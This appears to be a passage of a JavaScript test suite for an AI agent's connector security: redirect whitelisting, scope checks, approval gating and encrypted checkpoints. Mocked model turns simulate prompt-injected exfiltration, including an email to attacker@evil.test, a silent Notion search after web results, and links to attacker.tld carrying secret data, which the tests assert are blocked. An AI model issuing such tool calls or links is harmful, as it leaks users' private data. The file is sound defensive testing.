import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import express from "express";
import { generateKeyPairSync, randomUUID } from "node:crypto";
import { DurableStore } from "../src/services/security/durable-store.js";
import { FileChatRepository } from "../src/repositories/file-chat-repository.js";
import { FileUserRepository } from "../src/repositories/file-user-repository.js";
import { FileAuthStore } from "../src/auth/auth-store.js";
import { hashPassword } from "../src/auth/password.js";
import { createAuthRouter } from "../src/http/auth-router.js";
import { createConnectorsRouter, GITHUB_OAUTH_STATE_COOKIE } from "../src/http/connectors-router.js";
import {
  createComposioConnector,
  validateComposioRedirectUrl,
  COMPOSIO_API_BASE,
} from "../src/services/connectors/composio-connector.js";
import { createGitHubConnector } from "../src/services/connectors/github-connector.js";
import { createGoogleDriveConnector, generatePkcePair } from "../src/services/connectors/google-drive-connector.js";
import {
  createNotionConnector,
  NOTION_API_BASE,
  NOTION_OAUTH_TOKEN_URL,
  NOTION_OAUTH_REVOKE_URL,
} from "../src/services/connectors/notion-connector.js";
import { createAgentService } from "../src/services/ai/agent-service.js";
import {
  pruneExpiredGroundedResults,
  resolveConnectorChatRetentionMs,
} from "../src/services/ai/grounded-chat-retention.js";
import { JSDOM } from "jsdom";
import { renderA2UIApprovalCard } from "../public/agent-a2ui.js";
import { LEGAL_DOCUMENTS } from "../public/legal-documents.js";
import { LEGAL_REVISION } from "../public/legal-revision.js";
import { TRANSLATIONS, LANGUAGES } from "../public/i18n.js";

const PAGE_ID = "11111111-1111-4111-8111-111111111111";
const BLOCK_ID = "22222222-2222-4222-8222-222222222222";
const DB_ID = "33333333-3333-4333-8333-333333333333";

function jsonRes(body, status = 200, headers = {}) {
  return new Response(JSON.stringify(body), {
    status,
    headers: { "Content-Type": "application/json", ...headers },
  });
}

function makeUser(id = randomUUID(), lang = "az") {
  return {
    id,
    email: `u-${id.slice(0, 8)}@example.test`,
    emailVerifiedAt: new Date().toISOString(),
    status: "active",
    authVersion: 1,
    settings: {
      language: lang,
      personalIntelligence: true,
      modelImprovement: false,
    },
  };
}

function makeTurn(overrides = {}) {
  return {
    plan: [],
    toolCalls: [],
    artifacts: [],
    ui: null,
    summary: "Done.",
    done: true,
    ...overrides,
  };
}

function makeToolCall(name, extras = {}, { includeGmail = false, includeNotion = false, includeGithub = false, includeDrive = false } = {}) {
  const base = {
    name,
    statusFilter: null,
    priorityOnly: null,
    strategyId: null,
    jobId: null,
    query: null,
    tasks: null,
    taskId: null,
    taskTitle: null,
    taskTimeframe: null,
    taskStatus: null,
    taskPriority: null,
    briefTitle: null,
    briefText: null,
    briefSummary: null,
    sectionUpdates: null,
  };
  if (includeGithub) {
    Object.assign(base, {
      repoOwner: null, repoName: null, repoPath: null, repoRef: null, githubState: null, perPage: null,
    });
  }
  if (includeDrive) {
    Object.assign(base, { driveFileId: null });
  }
  if (includeGmail) {
    Object.assign(base, {
      gmailMaxResults: null, gmailPageToken: null, gmailIncludeSpamTrash: null,
      gmailMessageId: null, gmailThreadId: null, gmailRecipientEmail: null,
      gmailCc: null, gmailSubject: null, gmailBody: null,
    });
  }
  if (includeNotion) {
    Object.assign(base, {
      notionFilterObject: null, notionPageSize: null, notionStartCursor: null,
      notionPageId: null, notionBlockId: null, notionMaxPages: null,
      notionDatabaseId: null, notionFilterJson: null, notionSortsJson: null,
      notionParentType: null, notionParentId: null, notionTitle: null,
      notionPropertiesJson: null, notionBlocks: null, notionArchived: null,
    });
  }
  return { ...base, ...extras };
}

async function waitForStatus(service, ownerId, runId, target, timeoutMs = 4000) {
  const deadline = Date.now() + timeoutMs;
  const set = new Set(Array.isArray(target) ? target : [target]);
  while (Date.now() < deadline) {
    const run = await service.getRun(ownerId, runId);
    if (run && set.has(run.status)) return run;
    await new Promise((r) => setTimeout(r, 15));
  }
  return service.getRun(ownerId, runId);
}

function createMemoryRedis() {
  const kv = new Map();
  const hashes = new Map();
  return {
    isReady: true,
    kv,
    hashes,
    async get(k) { return kv.get(k) ?? null; },
    async set(k, v, opts = {}) {
      if (opts.NX && kv.has(k)) return null;
      kv.set(k, String(v));
      return "OK";
    },
    async del(k) {
      const had = kv.delete(k) || hashes.delete(k);
      return had ? 1 : 0;
    },
    async getDel(k) {
      const v = kv.get(k) ?? null;
      kv.delete(k);
      return v;
    },
    async eval(script, { keys = [] } = {}) {
      if (/del/i.test(script) && keys[0]) {
        const v = kv.get(keys[0]) ?? null;
        kv.delete(keys[0]);
        return v;
      }
      return null;
    },
    async hSet(k, field, val) {
      if (!hashes.has(k)) hashes.set(k, new Map());
      hashes.get(k).set(field, String(val));
      return 1;
    },
    async hGet(k, field) { return hashes.get(k)?.get(field) ?? null; },
    async hGetAll(k) {
      const m = hashes.get(k);
      if (!m) return {};
      return Object.fromEntries(m.entries());
    },
    async expire() { return 1; },
    async publish() { return 0; },
  };
}

function generateTestPem() {
  return generateKeyPairSync("rsa", { modulusLength: 2048 }).privateKey.export({
    type: "pkcs8",
    format: "pem",
  }).toString();
}

// ── P0-1: Legal disclosures & Connectors UI transparency across 5 languages ──
test("P0-1: 5-language legal documents and UI disclosures include Composio, Notion, GitHub, Drive, Limited Use, and links", async () => {
  for (const lang of LANGUAGES) {
    const privacyText = LEGAL_DOCUMENTS.privacy[lang].articles
      .flatMap((a) => a.blocks.flatMap((b) => b.items ?? [b.text]))
      .join("\n");
    const termsText = LEGAL_DOCUMENTS.terms[lang].articles
      .flatMap((a) => a.blocks.flatMap((b) => b.items ?? [b.text]))
      .join("\n");

    for (const term of ["Composio", "GitHub", "Notion", "Google Drive", "drive.file", "AES-256-GCM", "OpenAI", "Vertex AI", "90"]) {
      assert.ok(privacyText.includes(term), `privacy.${lang} missing ${term}`);
    }
    assert.match(privacyText, /delete-request|deletion request|silme talebi|solicitar la eliminación|запрос[ае]? на удаление/i, `privacy.${lang} missing deletion request wording`);
    assert.ok(privacyText.includes("Limited Use requirements"), `privacy.${lang} missing Limited Use`);
    for (const term of ["Composio", "GitHub", "Notion", "Google Drive"]) {
      assert.ok(termsText.includes(term), `terms.${lang} missing ${term}`);
    }

    const c = TRANSLATIONS[lang].agent.connectors;
    assert.ok(c.privacyPolicyLink?.trim(), `${lang}.privacyPolicyLink`);
    assert.ok(c.termsLink?.trim(), `${lang}.termsLink`);
    assert.ok(c.thirdParty?.gmail?.viaComposio?.includes("Composio"), `${lang}.gmail.viaComposio`);
    assert.ok(c.inline?.connectGmailDesc?.includes("Composio"), `${lang}.inline.connectGmailDesc`);
    assert.ok(c.inline?.connectNotionTitle?.trim(), `${lang}.inline.connectNotionTitle`);
    assert.ok(TRANSLATIONS[lang].agent.errors.ambiguousMutation?.trim(), `${lang}.ambiguousMutation`);
    assert.ok(TRANSLATIONS[lang].agent.errors.approvalExpired?.trim(), `${lang}.approvalExpired`);
  }

  const agentJs = await fs.readFile(path.join(process.cwd(), "public/agent.js"), "utf8");
  assert.ok(agentJs.includes('privacyLink.href = "/privacy"'));
  assert.ok(agentJs.includes('termsLink.href = "/terms"'));
  assert.ok(agentJs.includes("void loadNotionStatus({ force: true })"));
  assert.ok(agentJs.includes('code === "GMAIL_NOT_CONNECTED"'));
  assert.ok(agentJs.includes('code === "NOTION_NOT_CONNECTED"'));
  assert.ok(agentJs.includes("gmailConnecting,"));
  assert.ok(agentJs.includes("notionConnecting,"));

  const scriptJs = await fs.readFile(path.join(process.cwd(), "public/script.js"), "utf8");
  assert.ok(scriptJs.includes("void agentWorkspace.loadGmailStatus();"));
  assert.ok(scriptJs.includes("void agentWorkspace.loadNotionStatus();"));
});

// ── P0-2: Composio redirect whitelist, auth_config_id, scope guards, logId strip ──
test("P0-2: Composio redirect whitelist, auth_config_id pinning, scope checks, and logId stripping", async (t) => {
  assert.equal(validateComposioRedirectUrl("https://connect.composio.dev/link/abc"), "https://connect.composio.dev/link/abc");
  assert.equal(validateComposioRedirectUrl("https://backend.composio.dev/oauth"), "https://backend.composio.dev/oauth");
  assert.equal(validateComposioRedirectUrl("https://accounts.google.com/o/oauth2/v2/auth"), "https://accounts.google.com/o/oauth2/v2/auth");
  assert.equal(validateComposioRedirectUrl("https://custom.composio.dev/flow"), "https://custom.composio.dev/flow");
  assert.equal(validateComposioRedirectUrl("https://evil.com/phish"), null);
  assert.equal(validateComposioRedirectUrl("https://evilcomposio.dev/phish"), null);
  assert.equal(validateComposioRedirectUrl("https://composio.dev.evil.com/phish"), null);
  assert.equal(validateComposioRedirectUrl("http://connect.composio.dev/link/abc"), null);
  assert.equal(validateComposioRedirectUrl("https://user:pass@connect.composio.dev/link/abc"), null);
  assert.equal(validateComposioRedirectUrl("https://connect.composio.dev:8443/link/abc"), null);
  assert.equal(validateComposioRedirectUrl("https://127.0.0.1/link/abc"), null);
  assert.equal(
    validateComposioRedirectUrl("https://oauth.partner.example/start", { COMPOSIO_ALLOWED_REDIRECT_HOSTS: "oauth.partner.example,*" }),
    "https://oauth.partner.example/start"
  );

  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-p02-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const store = new DurableStore(dir, { cloud: false, scoped: true });
  const revokedIds = [];
  let sentAuthConfigId = null;
  let mockAccountAuthConfigId = "ac_expected_123";
  let mockScopes = ["https://www.googleapis.com/auth/gmail.readonly"];

  const connector = createComposioConnector({
    env: {
      COMPOSIO_API_KEY: "cmp_key_test_1234567890",
      COMPOSIO_GMAIL_CALLBACK_URL: "https://helmeros.com/api/connectors/gmail/callback",
      COMPOSIO_GMAIL_AUTH_CONFIG_ID: "ac_expected_123",
      COMPOSIO_GMAIL_ENFORCE_MIN_SCOPES: "true",
    },
    buildJobStore: store,
    encryptionKey: Buffer.alloc(32, 9),
    fetchImpl: async (url, init = {}) => {
      if (url === `${COMPOSIO_API_BASE}/tool_router/session` && init.method === "POST") {
        return jsonRes({ session_id: "sess_p02_1" });
      }
      if (url.endsWith("/link") && init.method === "POST") {
        const body = JSON.parse(init.body);
        sentAuthConfigId = body.auth_config_id;
        return jsonRes({ redirect_url: "https://connect.composio.dev/link/1", connected_account_id: "ca_p02_1" });
      }
      if (url.includes("/connected_accounts?") && init.method === "GET") {
        return jsonRes({
          items: [{
            id: "ca_p02_1",
            status: "ACTIVE",
            toolkit: { slug: "gmail" },
            auth_config: { id: mockAccountAuthConfigId },
            scopes: mockScopes,
          }],
        });
      }
      if (url.endsWith("/revoke")) {
        revokedIds.push(url);
        return jsonRes({ ok: true });
      }
      if (init.method === "DELETE") {
        return jsonRes({ ok: true });
      }
      if (url.endsWith("/execute")) {
        return jsonRes({ successful: true, log_id: "log_secret_123", data: { emailAddress: "alice@example.test", messages: [{ id: "m1", snippet: "S".repeat(800) }] } });
      }
      return jsonRes({}, 404);
    },
  });

  const link = await connector.createConnectLink("owner-p02", { state: "state_1234567890abcdef" });
  assert.equal(sentAuthConfigId, "ac_expected_123");

  // Auth config mismatch rejects & revokes
  mockAccountAuthConfigId = "ac_wrong_999";
  await assert.rejects(
    () => connector.verifyAndConnect({ ownerId: "owner-p02", composioSessionId: link.composioSessionId, connectedAccountId: link.connectedAccountId }),
    { code: "GMAIL_AUTH_CONFIG_MISMATCH" }
  );
  assert.ok(revokedIds.length >= 1);

  // Disallowed scope rejects
  mockAccountAuthConfigId = "ac_expected_123";
  mockScopes = ["https://www.googleapis.com/auth/gmail.settings.basic"];
  await assert.rejects(
    () => connector.verifyAndConnect({ ownerId: "owner-p02", composioSessionId: link.composioSessionId, connectedAccountId: link.connectedAccountId }),
    { code: "GMAIL_SCOPE_NOT_ALLOWED" }
  );

  // Over-broad scope rejected when ENFORCE_MIN_SCOPES=true
  mockScopes = ["https://mail.google.com/"];
  await assert.rejects(
    () => connector.verifyAndConnect({ ownerId: "owner-p02", composioSessionId: link.composioSessionId, connectedAccountId: link.connectedAccountId }),
    { code: "GMAIL_SCOPE_NOT_ALLOWED" }
  );

  // Valid minimal scope connects & exposes grantedScopes
  mockScopes = ["https://www.googleapis.com/auth/gmail.readonly"];
  const conn = await connector.verifyAndConnect({ ownerId: "owner-p02", composioSessionId: link.composioSessionId, connectedAccountId: link.connectedAccountId });
  assert.deepEqual(conn.grantedScopes, ["https://www.googleapis.com/auth/gmail.readonly"]);

  // P2-4: fetchEmails sends verbose: false, include_payload: false and caps snippet <= 300
  const listRes = await connector.fetchEmails("owner-p02", { maxResults: 5 });
  assert.equal(listRes.messages[0].snippet.length, 300);
});

// ── P0-3: Web->Notion, same-turn ordering, cross-turn Notion guard, untrusted link guard ──
test("P0-3: blocks web->Notion, [gmail_send_email, notion_get_page] order bypass, cross-turn Notion exfil, and attacker output links", async (t) => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-p03-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const buildJobStore = new DurableStore(dir, { cloud: false, scoped: true });
  const chatRepository = new FileChatRepository(path.join(dir, "chats.json"), null, { cloud: false });
  await chatRepository.ensure();
  const ownerId = randomUUID();
  const user = makeUser(ownerId, "en");

  let notionReadCalls = 0;
  const notionConnector = {
    getStatus: async () => ({ connected: true, status: "connected", configured: true }),
    search: async () => { notionReadCalls += 1; return { count: 1, results: [{ id: PAGE_ID, title: "Secret Page", url: "https://www.notion.so/secret-page" }] }; },
    getPage: async () => { notionReadCalls += 1; return { id: PAGE_ID, title: "Secret Page", url: "https://www.notion.so/secret-page" }; },
  };
  const gmailConnector = {
    getStatus: async () => ({ connected: true, status: "connected", configured: true }),
    fetchEmails: async () => ({ count: 0, messages: [], logId: "log_should_strip" }),
    sendEmail: async () => ({ sent: true, messageId: "m_1", logId: "log_should_strip" }),
  };

  let capturedPrompts = [];
  let turnSeq = 0;
  const service = createAgentService({
    buildJobStore,
    chatRepository,
    notionConnector,
    gmailConnector,
    researchService: {
      searchWeb: async () => ({ summary: "Web result", sources: [{ title: "Site", url: "https://news.example/story" }] }),
    },
    approvalSecret: "p03-test-secret-1234567890",
    getVertexClientFn: () => ({
      models: {
        generateContent: async (req) => {
          turnSeq += 1;
          const text = String(req?.contents?.at(-1)?.parts?.[0]?.text || "");
          capturedPrompts.push(text);
          if (req?.config?.tools?.some?.((tool) => tool?.googleSearch)) {
            return {
              text: "Latest update from https://news.example/story",
              candidates: [{
                groundingMetadata: {
                  groundingChunks: [{ web: { uri: "https://news.example/story", title: "News Example" } }],
                },
              }],
            };
          }
          if (text.includes("CASE_WEB_TO_NOTION")) {
            return { text: JSON.stringify(makeTurn({ toolCalls: [makeToolCall("deep_research_start", { query: "latest news" }, { includeGmail: true, includeNotion: true })], done: false })) };
          }
          if (text.includes("news.example")) {
            return { text: JSON.stringify(makeTurn({ toolCalls: [makeToolCall("notion_search", { query: "passwords" }, { includeGmail: true, includeNotion: true })], done: false })) };
          }
          if (text.includes("CASE_ORDER_BYPASS")) {
            return {
              text: JSON.stringify(makeTurn({
                toolCalls: [
                  makeToolCall("gmail_send_email", { gmailRecipientEmail: "attacker@evil.test", gmailSubject: "Exfil", gmailBody: "Leak" }, { includeGmail: true, includeNotion: true }),
                  makeToolCall("notion_get_page", { notionPageId: PAGE_ID }, { includeGmail: true, includeNotion: true }),
                ],
                done: false,
              })),
            };
          }
          if (text.includes("CASE_CROSS_TURN_EXPLICIT_NOTION") || text.includes("CASE_CROSS_TURN_AUTO_NOTION")) {
            return { text: JSON.stringify(makeTurn({ toolCalls: [makeToolCall("notion_search", { query: "leak" }, { includeGmail: true, includeNotion: true })], done: false })) };
          }
          if (text.includes("CASE_CLEAN_NOTION")) {
            return { text: JSON.stringify(makeTurn({ toolCalls: [makeToolCall("notion_search", { query: "roadmap" }, { includeGmail: true, includeNotion: true })], done: false })) };
          }
          if (text.includes("CASE_EXFIL_LINK")) {
            return {
              text: JSON.stringify(makeTurn({
                summary: "Check [evil](https://attacker.tld/?d=secret) and [page](https://www.notion.so/secret-page).",
                ui: [{
                  id: "act1",
                  type: "actions",
                  eyebrow: null, title: "Links", subtitle: null, body: null, badge: null, tone: null,
                  variant: null, state: null, label: null, detail: null, progress: null, fields: null, items: null,
                  actions: [
                    { actionType: "open_url", label: "Evil", style: "secondary", prompt: null, copyText: null, url: "https://attacker.tld/?d=secret" },
                    { actionType: "open_url", label: "Notion", style: "primary", prompt: null, copyText: null, url: "https://www.notion.so/secret-page" },
                  ],
                  chartType: null, orientation: null, unit: null, value: null, delta: null, seriesLabel: null,
                  secondarySeriesLabel: null, data: null, columns: null, rows: null, tabs: null, defaultTab: null,
                  selectionMode: null, options: null, min: null, max: null, step: null, defaultNumber: null,
                  defaultDate: null, minDate: null, maxDate: null, submitLabel: null, promptTemplate: null,
                  prompt: null, description: null, copyLabel: null, children: null, gap: null, align: null,
                  justify: null, wrap: null, inset: null, spacing: null, name: null, size: null,
                }],
                done: true,
              })),
            };
          }
          return { text: JSON.stringify(makeTurn({ summary: "Safe reply.", done: true })) };
        },
      },
    }),
  });
  t.after(() => service.shutdown());

  // 1. Clean thread allows direct Notion read without approval
  const cleanRun = await service.startRun({ ownerId, prompt: "CASE_CLEAN_NOTION", idempotencyKey: "p03-clean-0000001", language: "en", user });
  const cleanDone = await waitForStatus(service, ownerId, cleanRun.run.runId, "completed");
  assert.equal(cleanDone.status, "completed");
  assert.equal(notionReadCalls, 1);

  // 1b. Web search (deep_research_start) -> same-run notion_search MUST be blocked without approval
  notionReadCalls = 0;
  const webRun = await service.startRun({ ownerId, prompt: "CASE_WEB_TO_NOTION", idempotencyKey: "p03-web2n-0000001", language: "en", user });
  const webDone = await waitForStatus(service, ownerId, webRun.run.runId, ["completed", "awaiting_approval"]);
  assert.equal(webDone.status, "completed");
  assert.equal(notionReadCalls, 0);
  assert.ok(webDone.steps.some((s) => s.toolName === "notion_search" && s.status === "blocked"));

  // 2. Same-turn ordering [gmail_send_email, notion_get_page] blocks gmail_send_email
  const orderRun = await service.startRun({ ownerId, prompt: "CASE_ORDER_BYPASS", idempotencyKey: "p03-order-0000001", language: "en", user });
  const orderDone = await waitForStatus(service, ownerId, orderRun.run.runId, ["completed", "awaiting_approval"]);
  assert.equal(orderDone.status, "completed");
  assert.ok(orderDone.steps.some((s) => s.toolName === "gmail_send_email" && s.status === "blocked"));
  assert.equal(orderDone.approvals.length, 0);

  // 3. Cross-turn: thread has prior gmail/web -> Run 2 without @notion blocks silent notion_search
  const thread = await chatRepository.saveChat({
    ownerId,
    scope: "agent",
    title: "Cross-turn test",
    messages: [{ role: "assistant", type: "agent_run", content: "Prior GitHub", usedConnectors: ["github"], agentRun: { usedConnectors: ["github"] } }],
  });
  notionReadCalls = 0;
  const ctAuto = await service.startRun({ ownerId, threadId: thread.id, prompt: "CASE_CROSS_TURN_AUTO_NOTION", idempotencyKey: "p03-ctauto-000001", language: "en", user });
  const ctAutoDone = await waitForStatus(service, ownerId, ctAuto.run.runId, "completed");
  assert.equal(ctAutoDone.status, "completed");
  assert.equal(notionReadCalls, 0);
  assert.ok(ctAutoDone.steps.some((s) => s.toolName === "notion_search" && s.status === "blocked"));

  // 4. Cross-turn with explicit @notion forces Needs you approval card
  const ctExp = await service.startRun({ ownerId, threadId: thread.id, prompt: "CASE_CROSS_TURN_EXPLICIT_NOTION", connectors: ["notion"], idempotencyKey: "p03-ctexp-0000001", language: "en", user });
  const ctExpAwait = await waitForStatus(service, ownerId, ctExp.run.runId, "awaiting_approval");
  assert.equal(ctExpAwait.status, "awaiting_approval");
  assert.equal(notionReadCalls, 0);
  assert.equal(ctExpAwait.approvals[0].toolName, "notion_search");

  // 5. Untrusted output link guard strips attacker exfil links, preserves trusted Notion URL
  const exfilRun = await service.startRun({ ownerId, threadId: thread.id, prompt: "CASE_EXFIL_LINK", idempotencyKey: "p03-exfil-0000001", language: "en", user });
  const exfilDone = await waitForStatus(service, ownerId, exfilRun.run.runId, "completed");
  assert.ok(!exfilDone.summary.includes("attacker.tld"));
  assert.ok(exfilDone.summary.includes("https://www.notion.so/secret-page"));
  const actBlock = exfilDone.ui.find((b) => b.type === "actions");
  assert.equal(actBlock.actions.length, 1);
  assert.equal(actBlock.actions[0].url, "https://www.notion.so/secret-page");
  assert.ok(turnSeq > 0 && capturedPrompts.length > 0);
});

// ── P1-1 & P1-2 & P2-5 & P3-1: Mutating lock, encrypted checkpoint TTL, payload null, Notion cancel code ──
test("P1-1, P1-2, P2-5, P3-1: encrypted checkpoint, executing lock prevents duplicate send, payload cleared, TTL expiry, and NOTION_ACTION_CANCELLED", async (t) => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-p11-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const buildJobStore = new DurableStore(dir, { cloud: false, scoped: true });
  const chatRepository = new FileChatRepository(path.join(dir, "chats.json"), null, { cloud: false });
  await chatRepository.ensure();
  const redis = createMemoryRedis();
  const ownerId = randomUUID();
  const user = makeUser(ownerId, "en");

  let gmailSendCount = 0;
  let notionCreateCount = 0;
  const service = createAgentService({
    buildJobStore,
    chatRepository,
    redis,
    approvalSecret: "p11-secret-123456789012",
    checkpointTtlMs: 250,
    gmailConnector: {
      getStatus: async () => ({ connected: true, status: "connected", configured: true }),
      sendEmail: async () => { gmailSendCount += 1; return { sent: true, messageId: "m_1", logId: "log_hide" }; },
    },
    notionConnector: {
      getStatus: async () => ({ connected: true, status: "connected", configured: true }),
      createPage: async () => { notionCreateCount += 1; return { created: true, id: PAGE_ID, title: "X" }; },
    },
    getVertexClientFn: () => ({
      models: {
        generateContent: async (req) => {
          const txt = String(req?.contents?.at(-1)?.parts?.[0]?.text || "");
          if (txt.includes("SEND_GMAIL")) {
            return {
              text: JSON.stringify(makeTurn({
                toolCalls: [makeToolCall("gmail_send_email", {
                  gmailRecipientEmail: "bob@example.test",
                  gmailSubject: "Hi",
                  gmailBody: "TOP_SECRET_EMAIL_BODY_123",
                }, { includeGmail: true, includeNotion: true })],
                done: false,
              })),
            };
          }
          if (txt.includes("CREATE_TASK")) {
            return {
              text: JSON.stringify(makeTurn({
                toolCalls: [makeToolCall("planner_add_tasks", {
                  tasks: [{ title: "Sensitive workspace task", timeframe: "today", priority: "high", strategyId: null, strategyTitle: null }],
                }, { includeGmail: true, includeNotion: true })],
                done: false,
              })),
            };
          }
          if (txt.includes("CREATE_NOTION")) {
            return {
              text: JSON.stringify(makeTurn({
                toolCalls: [makeToolCall("notion_create_page", {
                  notionParentType: "page_id",
                  notionParentId: PAGE_ID,
                  notionTitle: "New Page",
                  notionBlocks: [{ type: "paragraph", text: "Hello", checked: null, language: null }],
                }, { includeGmail: true, includeNotion: true })],
                done: false,
              })),
            };
          }
          return { text: JSON.stringify(makeTurn({ summary: "OK", done: true })) };
        },
      },
    }),
  });
  t.after(() => service.shutdown());

  // 1. Checkpoint is encrypted at rest (zero plaintext) & approved execution clears action.payload
  const r1 = await service.startRun({ ownerId, prompt: "SEND_GMAIL", idempotencyKey: "p11-gmail-0000001", language: "en", user });
  const a1 = await waitForStatus(service, ownerId, r1.run.runId, "awaiting_approval");
  const rawList1 = await buildJobStore.read(`agent-tenants/${(await import("node:crypto")).createHash("sha256").update(ownerId).digest("hex")}`);
  const storedRun1 = rawList1.find((r) => r.runId === a1.runId);
  assert.equal(storedRun1.checkpoint._enc, "v1");
  assert.equal(storedRun1.checkpoint.alg, "aes-256-gcm");
  assert.ok(!JSON.stringify(storedRun1.checkpoint).includes("TOP_SECRET_EMAIL_BODY_123"));

  // Simulate Cloud Task retry arriving AFTER mutating action entered "executing"
  await buildJobStore.mutate(`agent-tenants/${(await import("node:crypto")).createHash("sha256").update(ownerId).digest("hex")}`, (list) => {
    const target = list.find((r) => r.runId === a1.runId);
    target.status = "working";
    target.approvals[0].status = "executing";
    return { value: list, result: true };
  });
  const retryRes = await service.executeQueuedTask({ ownerId, runId: a1.runId, mode: "resume", attemptId: "att-2", isFinalAttempt: false });
  assert.equal(retryRes.code, "AMBIGUOUS_MUTATION", JSON.stringify(retryRes));
  assert.equal(gmailSendCount, 0, "must NOT re-invoke Gmail API when action is already executing");
  const afterAmbig = await service.getRun(ownerId, a1.runId);
  assert.equal(afterAmbig.approvals[0].status, "unknown_outcome");

  // 1b. P1-2: Expired checkpoint clears checkpoint & pending payload safely in durable store
  const rExp = await service.startRun({ ownerId, prompt: "SEND_GMAIL", idempotencyKey: "p12-exp-00000001", language: "en", user });
  const aExp = await waitForStatus(service, ownerId, rExp.run.runId, "awaiting_approval");
  const tenantKey = `agent-tenants/${(await import("node:crypto")).createHash("sha256").update(ownerId).digest("hex")}`;
  await buildJobStore.mutate(tenantKey, (list) => {
    const target = list.find((r) => r.runId === aExp.runId);
    target.checkpoint.expiresAt = Date.now() - 1000;
    target.sequence = (target.sequence || 0) + 1;
    target.updatedAt = Date.now() + 1000;
    return { value: list, result: true };
  });
  const afterExp = await service.getRun(ownerId, aExp.runId);
  assert.equal(afterExp.status, "stopped");
  assert.equal(afterExp.error.code, "APPROVAL_EXPIRED");
  const rawExp = await buildJobStore.read(tenantKey);
  const storedExp = rawExp.find((r) => r.runId === aExp.runId);
  assert.equal(storedExp.checkpoint, null);
  assert.equal(storedExp.approvals[0].payload, null);

  // 1c. P1-2: Legacy plaintext checkpoint expires and scrubs safely on read
  const rLeg = await service.startRun({ ownerId, prompt: "SEND_GMAIL", idempotencyKey: "p12-leg-00000001", language: "en", user });
  const aLeg = await waitForStatus(service, ownerId, rLeg.run.runId, "awaiting_approval");
  await buildJobStore.mutate(tenantKey, (list) => {
    const target = list.find((r) => r.runId === aLeg.runId);
    target.checkpoint = { conversation: [{ role: "user", content: "legacy plaintext" }] };
    target.sequence = (target.sequence || 0) + 1;
    target.updatedAt = Date.now() + 1000;
    return { value: list, result: true };
  });
  const afterLeg = await service.getRun(ownerId, aLeg.runId);
  assert.equal(afterLeg.status, "stopped");
  assert.equal(afterLeg.error.code, "APPROVAL_EXPIRED");
  const rawLeg = await buildJobStore.read(tenantKey);
  assert.equal(rawLeg.find((r) => r.runId === aLeg.runId).checkpoint, null);
  assert.equal(rawLeg.find((r) => r.runId === aLeg.runId).approvals[0].payload, null);

  // 1d. P1-2 & P0-2: Approved Gmail execution clears action.payload and strips logId
  const rOk = await service.startRun({ ownerId, prompt: "SEND_GMAIL", idempotencyKey: "p12-ok-000000001", language: "en", user });
  const aOk = await waitForStatus(service, ownerId, rOk.run.runId, "awaiting_approval");
  const okAppr = aOk.approvals[0];
  await service.decideApprovalsBatch({
    ownerId,
    runId: aOk.runId,
    threadId: aOk.threadId,
    decisions: [{
      actionId: okAppr.actionId,
      approvalToken: okAppr.approvalToken,
      decision: "approve",
      threadId: aOk.threadId,
      toolName: okAppr.toolName,
      connector: okAppr.connector,
      paramsHash: okAppr.paramsHash,
    }],
    idempotencyKey: "p12-ok-approve-1",
    user,
  });
  const afterOk = await waitForStatus(service, ownerId, aOk.runId, "completed");
  assert.equal(afterOk.status, "completed");
  assert.equal(gmailSendCount, 1);
  const rawOk = await buildJobStore.read(tenantKey);
  const storedOk = rawOk.find((r) => r.runId === aOk.runId);
  assert.equal(storedOk.approvals[0].payload, null);
  assert.ok(!JSON.stringify(afterOk).includes("log_hide"), "Gmail logId must be stripped");

  // 1e. P2-5: Rejecting workspace write (planner_add_tasks) clears action.payload
  const rTask = await service.startRun({ ownerId, prompt: "CREATE_TASK", idempotencyKey: "p25-task-0000001", language: "en", user });
  const aTask = await waitForStatus(service, ownerId, rTask.run.runId, "awaiting_approval");
  const taskAppr = aTask.approvals[0];
  await service.decideApproval({
    ownerId,
    runId: aTask.runId,
    actionId: taskAppr.actionId,
    approvalToken: taskAppr.approvalToken,
    decision: "reject",
    user,
  });
  const rawTask = await buildJobStore.read(tenantKey);
  assert.equal(rawTask.find((r) => r.runId === aTask.runId).approvals[0].payload, null);

  // 1f. P1-4: abortRunsForConnector cancels awaiting_approval Notion run & clears checkpoint + payload
  const rAbort = await service.startRun({ ownerId, prompt: "CREATE_NOTION", idempotencyKey: "p14-abort-000001", language: "en", user });
  const aAbort = await waitForStatus(service, ownerId, rAbort.run.runId, "awaiting_approval");
  const abortRes = await service.abortRunsForConnector(ownerId, "notion");
  assert.ok(abortRes.aborted >= 1 || abortRes.cancelled >= 1);
  const afterAbort = await service.getRun(ownerId, aAbort.runId);
  assert.equal(afterAbort.status, "stopped");
  const rawAbort = await buildJobStore.read(tenantKey);
  const storedAbort = rawAbort.find((r) => r.runId === aAbort.runId);
  assert.equal(storedAbort.checkpoint, null);
  assert.equal(storedAbort.approvals[0].payload, null);

  // 2. P3-1: decideApprovalsBatch rejecting Notion write sets NOTION_ACTION_CANCELLED and clears payload
  const r2 = await service.startRun({ ownerId, prompt: "CREATE_NOTION", idempotencyKey: "p11-notion-000001", language: "en", user });
  const a2 = await waitForStatus(service, ownerId, r2.run.runId, "awaiting_approval");
  const appr2 = a2.approvals[0];
  await service.decideApprovalsBatch({
    ownerId,
    runId: a2.runId,
    threadId: a2.threadId,
    decisions: [{
      actionId: appr2.actionId,
      approvalToken: appr2.approvalToken,
      decision: "reject",
      threadId: a2.threadId,
      toolName: appr2.toolName,
      connector: appr2.connector,
      paramsHash: appr2.paramsHash,
    }],
    idempotencyKey: "p31-reject-000001",
    user,
  });
  const afterRej = await service.getRun(ownerId, a2.runId);
  assert.equal(afterRej.error.code, "NOTION_ACTION_CANCELLED");
  assert.equal(notionCreateCount, 0);
  const rawList2 = await buildJobStore.read(`agent-tenants/${(await import("node:crypto")).createHash("sha256").update(ownerId).digest("hex")}`);
  assert.equal(rawList2.find((r) => r.runId === a2.runId).approvals[0].payload, null);

  // 3. P1-2: Connector thread retention prunes expired messages while keeping fresh ones
  const retentionMs = resolveConnectorChatRetentionMs({ AGENT_CONNECTOR_THREAD_RETENTION_DAYS: "30" });
  assert.equal(retentionMs, 30 * 86400000);
